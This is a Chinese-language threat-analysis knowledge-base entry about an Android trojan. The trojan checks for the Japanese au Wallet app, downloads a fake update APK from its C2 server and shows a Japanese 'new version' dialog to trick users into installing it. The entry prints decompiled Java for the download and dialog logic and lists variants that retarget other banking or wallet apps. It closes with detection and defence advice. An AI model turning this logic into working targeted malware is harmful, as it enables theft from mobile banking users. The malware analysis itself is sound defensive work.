---
id: mobile-android-installed-package-check-fake-update-apk-download
title: Android 木马按已安装包名定向投放伪装更新 APK：检测 jp.auone.wallet 后从 C2 下载 /images/au.apk 并弹日文更新框诱导安装
type: scenario
domain: mobile
path: mobile/android
technique: installed-package-targeted-fake-update-apk
tags:
- android
- malware
- banker
- fake-update
- package-enumeration
- social-engineering
- apk-download
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1423
  verified_at: '2026-12-20T12:35:20+08:00'
  notes: 已对照原文与 img06/07 核对：scanInstallApp(jp.auone.wallet) && !new File(/sdcard/new.apk).exists()、sp.getValue(URL)+/images/au.apk 经 HttpUtil.getFile 下载、日文 AlertDialog 标题[重要]与正文「新しいバージョンがあります、アップグレードしてください。」均与截图一致；「日本预付卡应用 Au Wallet」与原文一致。未验证点：落盘路径 /sdcard/new.apk 系由存在性检查推断（HttpUtil.getFile 内部未展示）；未实机运行样本。
url: /docs/mobile/android/mobile-android-installed-package-check-fake-update-apk-download/
draft: false
kb_aliases:
- scanInstallApp 定向投放
- jp.auone.wallet 伪装更新
- au.apk 假更新
- 检测已安装应用 下发 APK
- 日文更新弹窗 诱导安装
- 按包名下发伪装更新
---

## 一句话结论

Type B 木马会检查设备是否安装了日本预付卡 App「au Wallet」（包名 `jp.auone.wallet`），且 `/sdcard/new.apk` 尚不存在时，才把配置里的 C2 URL 拼上 `/images/au.apk` 下载到 `/sdcard/new.apk`，随后弹出标题「[重要]」、正文「新しいバージョンがあります、アップグレードしてください。」的日文 AlertDialog，诱导用户点击安装这个"更新包"——实际是伪装成 Au Wallet 更新的恶意 APK。

## 原理

- **定向条件**：`HS.this.scanInstallApp("jp.auone.wallet")` 检查目标应用是否已安装；只看命中用户（本来就装了 au Wallet 的人）才下发仿冒更新，命中率高，无关设备不下载，降低暴露与流量。
- **防重复下载**：`!new File("/sdcard/new.apk").exists()` 保证只下载一次。
- **下载来源**：`HS.this.sp.getValue("URL", "")`（SharedPreferences 配置里的 C2 基址）拼接 `/images/au.apk`，经 `HttpUtil.getFile(...)` 落到 `/sdcard/new.apk`。
- **社工弹窗**：`AlertDialog.Builder(this).setTitle("[重要]").setMessage("新しいバージョンがあります、アップグレードしてください。")`——"有新版本，请升级"；与正版应用的更新提示一致，点击后走安装流程（诱导开启未知来源安装权限）。
- **日本限定**：Type B 样本硬编码日文字符串，只攻击日本；与多语言的 Type A（MaqHao/XLoader）形成对照。

## 触发条件

- 设备已安装 `jp.auone.wallet`（au Wallet）。
- 恶意 App 已运行并具备文件写权限/弹窗能力，配置中有 C2 URL。
- `/sdcard/new.apk` 不存在。
- 用户点击"更新"并允许安装未知来源应用。

## 利用步骤

1. 木马启动/定时任务枚举已安装应用，命中 `jp.auone.wallet` 且 `/sdcard/new.apk` 不存在。
2. 拼接 C2 URL：`URL + "/images/au.apk"`，用 `HttpUtil.getFile()` 下载到 `/sdcard/new.apk`。
3. 弹出日文更新提示框：「[重要] / 新しいバージョンがあります、アップグレードしてください。」。
4. 用户点击确认 → 触发安装（APK 伪装为 Au Wallet 的更新版本，实际上是恶意程序/仿冒界面）。

## PoC

反编译得到的判断与下载逻辑（原文图 07）：

```java
if ((HS.this.scanInstallApp("jp.auone.wallet")) && (!new File("/sdcard/new.apk").exists()))
try {
    StringBuilder localStringBuilder = new StringBuilder();
    localStringBuilder.append(HS.this.sp.getValue("URL", ""));
    localStringBuilder.append("/images/au.apk");
    HttpUtil.getFile(localStringBuilder.toString());
} catch (Exception localException) {
    ...
}
```

诱导安装的弹窗（原文图 06）：

```java
setContentView(2130968603);
new AlertDialog.Builder(this)
    .setMessage("新しいバージョンがあります、アップグレードしてください。")
    .setTitle("[重要]")
    {
        public void onClick(DialogInterface paramAnonymousDialogInterface, int paramAnonymousInt) {
            // 触发安装 /sdcard/new.apk
        }
    };
```

## 变体与关联

- 变体：已安装检测可用 `getPackageManager().getPackageInfo(...)`/`queryIntentActivities`；目标可换成银行、支付、钱包等高价值 App；落地可写 `/sdcard` 或应用私有目录；诱导安装也可改为直接拉起 `ACTION_VIEW`/`ACTION_INSTALL_PACKAGE`。
- 关联：[[mobile-android-apk-version-spoof-bypass-forced-update]]（分析侧：伪造版本号绕过强更校验）；[[mobile-android-update-dialog-cancel-button-boolean-bypass]]（分析侧：取消按钮布尔返回绕过）；[[mobile-android-apk-assets-encrypted-payload-zlib-aes-extract]]（同一批 Type B 样本的加密载荷提取）。
- 边界：Android 11+ 默认限制包可见性（枚举已安装应用需 QUERY_ALL_PACKAGES 或 <queries> 声明），命中率会受影响；用户拒绝"未知来源"则安装失败。

## 检测与防御

- 检测：应用调用 `getInstalledPackages`/`queryIntentActivities` 或声明 `QUERY_ALL_PACKAGES`；从非官方地址下载 APK 到 `/sdcard`；出现日文"更新/升级"弹窗并要求安装未知来源应用。
- 防御：只从官方商店更新应用；关闭未知来源安装；Google Play Protect 扫描；Android 11+ 包可见性限制；对下载的 APK 校验签名与合法应用是否一致。
- 响应：提取 C2（`URL` 配置）与 `/images/au.apk` 样本作为 IOC，下架/封堵并排查同源分发。
